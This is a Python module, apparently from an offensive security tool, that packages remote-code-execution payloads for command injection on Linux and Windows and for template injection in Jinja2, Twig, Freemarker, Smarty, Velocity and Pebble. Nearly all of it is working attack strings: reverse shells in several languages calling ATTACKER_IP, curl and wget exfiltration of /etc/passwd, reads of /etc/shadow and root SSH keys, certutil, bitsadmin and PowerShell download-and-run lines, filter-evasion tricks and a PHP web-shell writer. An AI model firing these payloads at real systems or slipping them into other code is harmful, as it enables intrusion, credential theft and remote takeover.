"""
RCE Standard Payloads - Elite Arsenal

300+ RCE payloads covering Linux, Windows, and bypass techniques.

Author: V-8 Security Research Team
"""

from typing import List


# =============================================================================
# LINUX COMMAND INJECTION
# =============================================================================

LINUX_BASIC: List[str] = [
    "; id", "| id", "|| id", "&& id", "& id",
    "; whoami", "| whoami", "|| whoami", "&& whoami",
    "; uname -a", "| uname -a",
    "; cat /etc/passwd", "| cat /etc/passwd",
    "; ls -la", "| ls -la",
    "; pwd", "| pwd",
    "; env", "| env",
    "`id`", "$(id)",
    "`whoami`", "$(whoami)",
    "`cat /etc/passwd`", "$(cat /etc/passwd)",
]

LINUX_ADVANCED: List[str] = [
    # Reverse shells
    "; bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1",
    "; bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'",
    "; /bin/bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1",
    "; nc ATTACKER_IP 4444 -e /bin/bash",
    "; nc -e /bin/sh ATTACKER_IP 4444",
    "; rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER_IP 4444 >/tmp/f",
    "; python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"ATTACKER_IP\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
    "; python3 -c 'import os,pty,socket;s=socket.socket();s.connect((\"ATTACKER_IP\",4444));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn(\"/bin/bash\")'",
    "; perl -e 'use Socket;$i=\"ATTACKER_IP\";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'",
    "; ruby -rsocket -e'f=TCPSocket.open(\"ATTACKER_IP\",4444).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'",
    "; php -r '$sock=fsockopen(\"ATTACKER_IP\",4444);exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    
    # Data exfiltration
    "; curl http://ATTACKER_IP/?data=$(cat /etc/passwd | base64)",
    "; wget http://ATTACKER_IP/?data=$(whoami)",
    "; curl http://ATTACKER_IP/$(hostname)",
    
    # File operations
    "; cat /etc/shadow",
    "; cat /root/.ssh/id_rsa",
    "; cat /root/.bash_history",
    "; find / -name '*.conf' 2>/dev/null",
    "; find / -perm -u=s -type f 2>/dev/null",
]

LINUX_OBFUSCATED: List[str] = [
    # Wildcard bypass
    "/???/??t /???/??ss??",
    "/???/???/c?rl ATTACKER_IP",
    "/???/???/w?et ATTACKER_IP",
    
    # Quote bypass
    "w'h'o'am'i",
    'w"h"o"a"m"i',
    "c'a't /e't'c/p'a's's'w'd",
    "c\"a\"t /e\"t\"c/p\"a\"s\"s\"w\"d",
    
    # IFS bypass
    "${IFS}cat${IFS}/etc/passwd",
    "cat$IFS/etc/passwd",
    "cat${IFS}/etc/passwd",
    
    # Brace expansion
    "{cat,/etc/passwd}",
    "{ls,-la}",
    "{wget,http://ATTACKER_IP/shell.sh}",
    
    # Variable manipulation
    "${PATH:0:1}bin${PATH:0:1}id",
    "i$()d",
    "i''d",
    "wh''oami",
    "who$()ami",
    
    # Hex/octal
    "$'\\x63\\x61\\x74\\x20\\x2f\\x65\\x74\\x63\\x2f\\x70\\x61\\x73\\x73\\x77\\x64'",  # cat /etc/passwd
    "$(printf '\\x63\\x61\\x74\\x20\\x2f\\x65\\x74\\x63\\x2f\\x70\\x61\\x73\\x73\\x77\\x64')",
    
    # Base64
    "; echo Y2F0IC9ldGMvcGFzc3dk | base64 -d | bash",
    "; bash -c '{echo,Y2F0IC9ldGMvcGFzc3dk}|{base64,-d}|{bash,-i}'",
]


# =============================================================================
# WINDOWS COMMAND INJECTION
# =============================================================================

WINDOWS_BASIC: List[str] = [
    "& whoami", "| whoami", "|| whoami", "&& whoami",
    "& dir", "| dir",
    "& type C:\\Windows\\win.ini",
    "| type C:\\Windows\\win.ini",
    "& net user",
    "& net localgroup administrators",
    "& ipconfig",
    "& ipconfig /all",
    "& systeminfo",
    "& tasklist",
    "& hostname",
    "& set",
]

WINDOWS_ADVANCED: List[str] = [
    # PowerShell
    "| powershell -c whoami",
    "| powershell -c \"Get-Process\"",
    "| powershell -c \"Get-Service\"",
    "| powershell -enc BASE64_ENCODED_COMMAND",
    "| powershell IEX(New-Object Net.WebClient).DownloadString('http://ATTACKER_IP/shell.ps1')",
    "| powershell -c \"$c=New-Object Net.Sockets.TcpClient('ATTACKER_IP',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()\"",
    
    # CMD
    "& cmd /c whoami",
    "& cmd /c dir",
    "& cmd /c type C:\\Users\\Administrator\\Desktop\\flag.txt",
    
    # certutil (download)
    "& certutil -urlcache -split -f http://ATTACKER_IP/shell.exe C:\\Windows\\Temp\\shell.exe",
    
    # bitsadmin (download)
    "& bitsadmin /transfer job /download /priority high http://ATTACKER_IP/shell.exe C:\\Windows\\Temp\\shell.exe",
]

WINDOWS_OBFUSCATED: List[str] = [
    # Caret insertion
    "w^h^o^a^m^i",
    "n^e^t u^s^e^r",
    
    # Environment variables
    "%COMSPEC% /c whoami",
    "cmd /c %CD%\\..\\..\\Windows\\System32\\whoami.exe",
    
    # Double quotes
    'w""hoami',
    'n""et user',
]


# =============================================================================
# TEMPLATE INJECTION (SSTI)
# =============================================================================

SSTI_PAYLOADS: List[str] = [
    # Jinja2 (Python)
    "{{7*7}}",
    "{{config}}",
    "{{config.items()}}",
    "{{self.__class__.__mro__[2].__subclasses__()}}",
    "{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}",
    "{{''.__class__.__mro__[2].__subclasses__()[59].__init__.__globals__['__builtins__']['__import__']('os').popen('id').read()}}",
    "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
    
    # Twig (PHP)
    "{{7*7}}",
    "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}",
    "{{['id']|filter('system')}}",
    "{{['cat /etc/passwd']|filter('exec')}}",
    
    # Freemarker (Java)
    "${7*7}",
    "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ex(\"id\")}",
    "[#assign ex='freemarker.template.utility.Execute'?new()]${ex('id')}",
    
    # Smarty (PHP)
    "{php}echo `id`;{/php}",
    "{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,\"<?php passthru($_GET['cmd']); ?>\",self::clearConfig())}",
    
    # Velocity (Java)
    "#set($str=$class.inspect('java.lang.String').type)",
    "#set($chr=$class.inspect('java.lang.Character').type)",
    "#set($ex=$class.inspect('java.lang.Runtime').type.getRuntime().exec('id'))",
    
    # Pebble (Java)
    "{{ variable.getClass().forName('java.lang.Runtime').getRuntime().exec('id') }}",
]


def get_all_payloads() -> List[str]:
    all_payloads = []
    all_payloads.extend(LINUX_BASIC)
    all_payloads.extend(LINUX_ADVANCED)
    all_payloads.extend(LINUX_OBFUSCATED)
    all_payloads.extend(WINDOWS_BASIC)
    all_payloads.extend(WINDOWS_ADVANCED)
    all_payloads.extend(WINDOWS_OBFUSCATED)
    all_payloads.extend(SSTI_PAYLOADS)
    return all_payloads


def get_by_os(os_type: str) -> List[str]:
    if os_type.lower() in ("linux", "unix"):
        return LINUX_BASIC + LINUX_ADVANCED + LINUX_OBFUSCATED
    elif os_type.lower() in ("windows", "win"):
        return WINDOWS_BASIC + WINDOWS_ADVANCED + WINDOWS_OBFUSCATED
    return get_all_payloads()


__all__ = [
    'LINUX_BASIC', 'LINUX_ADVANCED', 'LINUX_OBFUSCATED',
    'WINDOWS_BASIC', 'WINDOWS_ADVANCED', 'WINDOWS_OBFUSCATED',
    'SSTI_PAYLOADS', 'get_all_payloads', 'get_by_os',
]
